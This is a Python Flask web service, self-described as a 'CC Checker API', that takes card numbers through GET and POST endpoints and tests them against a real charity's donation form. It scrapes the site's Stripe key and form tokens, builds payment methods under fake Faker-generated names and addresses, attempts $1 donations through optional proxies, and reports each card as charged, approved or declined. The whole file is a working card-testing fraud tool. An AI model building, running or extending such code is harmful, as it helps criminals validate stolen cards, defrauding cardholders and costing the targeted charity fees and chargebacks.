# app.py
from flask import Flask, request, jsonify
import requests
import re
import random
import uuid
from urllib.parse import unquote
from faker import Faker
from user_agent import generate_user_agent

app = Flask(__name__)

def get_ids():
    return str(uuid.uuid4()), str(uuid.uuid4()), str(uuid.uuid4())

def get_form_data(session, ua, proxy=None):
    try:
        r = session.get("https://ccfoundationorg.com/donate/", 
                       headers={'User-Agent': ua}, 
                       timeout=20,
                       proxies=proxy)
        if r.status_code != 200: 
            return None
        html = r.text
        fid = re.search(r'name="charitable_form_id" value="([^"]+)"', html)
        nonce = re.search(r'name="_charitable_donation_nonce" value="([^"]+)"', html)
        cid = re.search(r'name="campaign_id" value="([^"]+)"', html)
        pk = re.search(r'"key":"(pk_live_[^"]+)"', html) or re.search(r'pk_live_[a-zA-Z0-9_]+', html)
        
        if not all([fid, nonce, cid, pk]):
            return None
            
        pk_value = pk.group(1) if pk.groups() else pk.group(0)
        return pk_value, fid.group(1), nonce.group(1), cid.group(1)
    except Exception as e:
        return None

def create_pm(session, ua, pk, cc, mm, yy, cvc, proxy=None):
    try:
        fake = Faker()
        guid, muid, sid = get_ids()
        fn, ln = fake.first_name(), fake.last_name()
        
        headers = {
            'accept': 'application/json',
            'content-type': 'application/x-www-form-urlencoded',
            'origin': 'https://js.stripe.com',
            'referer': 'https://js.stripe.com/',
            'user-agent': ua,
        }
        
        data = {
            'type': 'card',
            'billing_details[name]': f'{fn} {ln}',
            'billing_details[email]': f"{fn.lower()}.{ln.lower()}{random.randint(100, 999)}@gmail.com",
            'billing_details[address][line1]': fake.street_address(),
            'billing_details[address][postal_code]': fake.zipcode(),
            'card[number]': cc,
            'card[cvc]': cvc,
            'card[exp_month]': mm,
            'card[exp_year]': yy,
            'guid': guid,
            'muid': muid,
            'sid': sid,
            'payment_user_agent': 'stripe.js/33c734767c; stripe-js-v3/33c734767c; card-element',
            'referrer': 'https://ccfoundationorg.com',
            'time_on_page': str(random.randint(30000, 90000)),
            'key': pk,
        }
        
        r = session.post("https://api.stripe.com/v1/payment_methods", 
                        headers=headers, 
                        data=data, 
                        timeout=20,
                        proxies=proxy)
        res = r.json()
        
        if r.status_code == 200:
            return res.get('id'), None
        else:
            err = res.get('error', {})
            error_message = err.get('message') or err.get('code') or 'Payment method creation failed'
            return None, error_message
    except Exception as e:
        return None, str(e)

def make_donation(session, ua, fid, nonce, cid, pm, proxy=None):
    try:
        fake = Faker()
        fn, ln = fake.first_name(), fake.last_name()
        
        headers = {
            'accept': 'application/json, text/javascript, */*; q=0.01',
            'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
            'origin': 'https://ccfoundationorg.com',
            'referer': 'https://ccfoundationorg.com/donate/',
            'user-agent': ua,
            'x-requested-with': 'XMLHttpRequest',
        }
        
        data = {
            'charitable_form_id': fid,
            fid: '',
            '_charitable_donation_nonce': nonce,
            '_wp_http_referer': '/donate/',
            'campaign_id': cid,
            'description': 'CC Foundation Donation Form',
            'ID': '0',
            'donation_amount': 'custom',
            'custom_donation_amount': '1.00',
            'recurring_donation': 'once',
            'title': random.choice(['Mr', 'Mrs', 'Ms']),
            'first_name': fn,
            'last_name': ln,
            'email': f"{fn.lower()}.{ln.lower()}@gmail.com",
            'address': fake.street_address(),
            'postcode': fake.zipcode(),
            'city': fake.city(),
            'country': 'US',
            'gateway': 'stripe',
            'stripe_payment_method': pm,
            'action': 'make_donation',
            'form_action': 'make_donation',
        }
        
        r = session.post("https://ccfoundationorg.com/wp-admin/admin-ajax.php", 
                        headers=headers, 
                        data=data, 
                        timeout=25,
                        proxies=proxy)
        
        try:
            res = r.json()
        except:
            if 'thank you' in r.text.lower() or 'thankyou' in r.text.lower():
                return {'status': 'Charged', 'message': 'Transaction completed successfully'}
            if 'insufficient' in r.text.lower():
                return {'status': 'Approved', 'message': r.text[:200]}
            return {'status': 'Declined', 'message': r.text[:200]}
        
        if res.get('success'):
            return {'status': 'Charged', 'message': 'Transaction completed successfully'}
        
        errors = res.get('errors', [])
        if errors:
            if isinstance(errors, list):
                original_message = errors[0] if errors else 'Unknown error'
            else:
                original_message = str(errors)
            
            if 'insufficient' in original_message.lower():
                return {'status': 'Approved', 'message': original_message}
            else:
                return {'status': 'Declined', 'message': original_message}
        
        response_text = str(res).lower()
        if 'insufficient' in response_text:
            return {'status': 'Approved', 'message': str(res)}
        
        return {'status': 'Declined', 'message': str(res)}
        
    except Exception as e:
        return {'status': 'Error', 'message': str(e)}

def process_card(card_str, proxy=None):
    try:
        parts = re.split(r'[|:/]', card_str.strip())
        if len(parts) < 4:
            return {'success': False, 'error': 'Invalid format. Use: number|month|year|cvv'}
        
        cc, mm, yy, cvc = parts[0], parts[1], parts[2], parts[3]
        if len(yy) == 4:
            yy = yy[2:]
        
        session = requests.Session()
        ua = generate_user_agent()
        
        proxy_dict = None
        if proxy:
            proxy_dict = {
                'http': proxy,
                'https': proxy
            }
        
        form_data = get_form_data(session, ua, proxy_dict)
        if not form_data:
            return {'success': False, 'error': 'Website is currently down or unreachable'}
        
        pk, fid, nonce, cid = form_data
        pm, pm_error = create_pm(session, ua, pk, cc, mm, yy, cvc, proxy_dict)
        
        if not pm:
            if pm_error and 'insufficient' in pm_error.lower():
                return {
                    'success': True,
                    'card': f'{cc}|{mm}|{yy}|{cvc}',
                    'status': 'Approved',
                    'message': pm_error,
                    'By': '@babapakodumal (Supreme Leader)'
                }
            return {
                'success': True,
                'card': f'{cc}|{mm}|{yy}|{cvc}',
                'status': 'Declined',
                'message': pm_error,
                'By': '@babapakodumal (Supreme Leader)'
            }
        
        result = make_donation(session, ua, fid, nonce, cid, pm, proxy_dict)
        return {
            'success': True,
            'card': f'{cc}|{mm}|{yy}|{cvc}',
            'status': result['status'],
            'message': result['message'],
            'By': '@babapakodumal (Supreme Leader)'
        }
    except Exception as e:
        return {'success': False, 'error': str(e), 'By': '@babapakodumal (Supreme Leader)'}

# ENDPOINT: /SibaXCloud (GET method) - YAHI HAI TUJHE CHAHIYE
@app.route('/SibaXCloud/<path:card_details>', methods=['GET'])
def check_card_get(card_details):
    """GET: https://cc-checker-api.onrender.com/SibaXCloud/4111111111111111|12|26|123?proxy=http://proxy.com:8080"""
    card_str = unquote(card_details)
    proxy = request.args.get('proxy', None)
    result = process_card(card_str, proxy)
    return jsonify(result)

# ENDPOINT: /SibaXCloud (POST method)
@app.route('/SibaXCloud', methods=['POST'])
def check_card_post():
    """POST: {"card": "4111111111111111|12|26|123", "proxy": "http://proxy.com:8080"}"""
    data = request.json
    if not data or 'card' not in data:
        return jsonify({'success': False, 'error': 'Card details required'}), 400
    proxy = data.get('proxy', None)
    result = process_card(data['card'], proxy)
    return jsonify(result)

@app.route('/health', methods=['GET'])
def health_check():
    return jsonify({
        'status': 'healthy', 
        'service': 'CC Checker API',
        'endpoint': '/SibaXCloud',
        'By': '@babapakodumal (Supreme Leader)'
    })

@app.route('/', methods=['GET'])
def home():
    return jsonify({
        'name': 'CC Checker API',
        'version': '4.0',
        'endpoints': {
            '/SibaXCloud/{card}': 'GET - Check card directly in URL (proxy optional)',
            '/SibaXCloud': 'POST - Check card with JSON body (proxy optional)',
            '/health': 'GET - Health check'
        },
        'examples': {
            'GET (no proxy)': 'https://cc-checker-api.onrender.com/SibaXCloud/4111111111111111|12|26|123',
            'GET (with proxy)': 'https://cc-checker-api.onrender.com/SibaXCloud/4111111111111111|12|26|123?proxy=http://proxy.com:8080',
            'POST (no proxy)': '{"card": "4111111111111111|12|26|123"}',
            'POST (with proxy)': '{"card": "4111111111111111|12|26|123", "proxy": "http://proxy.com:8080"}'
        },
        'proxy_info': {
            'optional': 'Proxy is completely optional',
            'formats': ['http://proxy.com:8080', 'http://user:pass@proxy.com:8080', 'socks5://proxy.com:1080'],
            'default': 'If no proxy provided, uses direct connection'
        },
        'By': '@babapakodumal (Supreme Leader)'
    })

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=10000)